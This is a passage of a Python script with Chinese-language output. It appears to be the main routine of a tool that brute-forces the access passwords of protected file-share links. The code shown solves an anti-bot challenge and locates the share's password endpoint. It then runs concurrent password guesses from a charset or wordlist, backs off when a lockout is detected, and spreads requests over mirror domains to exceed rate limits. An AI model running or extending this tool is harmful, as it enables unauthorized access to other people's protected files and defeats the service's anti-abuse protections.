                sys.exit(f"[!] 打开分享页失败: {exc}")
            if rounds and attempt == 0:
                print(f"[*] 过盾 acw_sc__v2: {rounds} 轮挑战已解开")
            ajax_url, fields, pwd_field, kind = parse_share_page(r.text, r.url)
            if ajax_url:
                break
            if looks_mobile(r.text):
                print(f"[*] 第 {attempt + 1} 次取页拿到移动版页面 (m3.css), 换桌面 UA 重试")
                seed.close()
                time.sleep(0.8)
                continue
            break
        if r.status_code != 200:
            print(f"[!] 分享页 HTTP {r.status_code}, 继续解析")
        cookies = seed.cookies.get_dict()
        seed.close()

        print(f"[*] 分享页   : {r.url}  ({len(r.text)} bytes)")
        meta = extract_meta(r.text)
        if meta:
            print(f"[*] 页面信息 : {meta}")
        if not ajax_url:
            open("share_page.html", "w", encoding="utf-8").write(r.text)
            sys.exit("[!] 没定位到密码接口; 页面已存 share_page.html 供人工查看")
        print(f"[*] 接口形态 : {kind}")
        print(f"[*] ajax 接口: {ajax_url}")
        print(f"[*] 固定字段 : { {k: (str(v)[:36] + '…' if len(str(v)) > 36 else v) for k, v in fields.items()} }")
        print(f"[*] 密码字段 : {pwd_field}")
        print(f"[*] Cookie   : {list(cookies.keys())}")
    else:
        if not (args.ajax and args.sign):
            sys.exit("[!] 需要 --url, 或同时提供 --ajax 与 --sign")
        ajax_url = args.ajax
        fields = {"action": "downprocess", "sign": args.sign, "kd": "1"}
        pwd_field = "p"
        referer = referer or origin_of(args.ajax)
        print(f"[*] ajax 接口: {ajax_url} (手工 sign)")

    gen, total = candidate_iter(args)
    desc = f"{total}" if total is not None else "字典"
    if total is not None and not args.wordlist:
        desc += (f"  (字符集 {len(args.charset)} 字符, 长度 "
                 + (f"{args.length_min}~{args.length})" if args.progressive else f"{args.length})"))
    print(f"[*] 候选空间 : {desc}")
    print(f"[*] 并发 {args.threads} | 全局限速 {args.rps} req/s | 超时 {args.timeout}s | 风控退避 {args.lock_sleep}s 起翻倍")
    if args.multi_endpoint and args.url:
        print(f"[*] 端点模式 : 多镜像 /ajaxm.php 池 ({len(args.mirrors)} 个域, "
              f"每域独立限速 {args.per_endpoint_rps}/s, 理论上限 "
              f"{len(args.mirrors)*args.per_endpoint_rps:.0f}/s, 冷却 {args.endpoint_cooldown}s)")
        # 端点级节流已经管住了总速率, 全局闸门放开, 免得两重限速互相打架
        if args.rps > 0:
            args.rps = 0.0
            print("[*] 全局闸门已关闭 (端点级节流接管)")
    print()

    runner = Runner(args, ajax_url, fields, pwd_field, referer, cookies, proxies)
    try:
        return runner.run(gen, total)
    except KeyboardInterrupt:
        sys.stdout.write("\n")
        print(f"[!] 中断。已测 {runner.tested} 个。续跑: --wordlist ...")
        if args.checkpoint:
            _write_json(args.checkpoint, {"tested": runner.tested, "hit": None})
        return 130
    except Exception:
        sys.stdout.write("\n")
        print(f"[!!] 主线程异常退出, 已测 {runner.tested} 个。traceback:")
        traceback.print_exc()
        if args.checkpoint:
            _write_json(args.checkpoint, {"tested": runner.tested, "hit": None, "error": "main-thread"})
        return 1
    finally:
        if runner.logf:
            runner.logf.close()


if __name__ == "__main__":
    sys.exit(main())
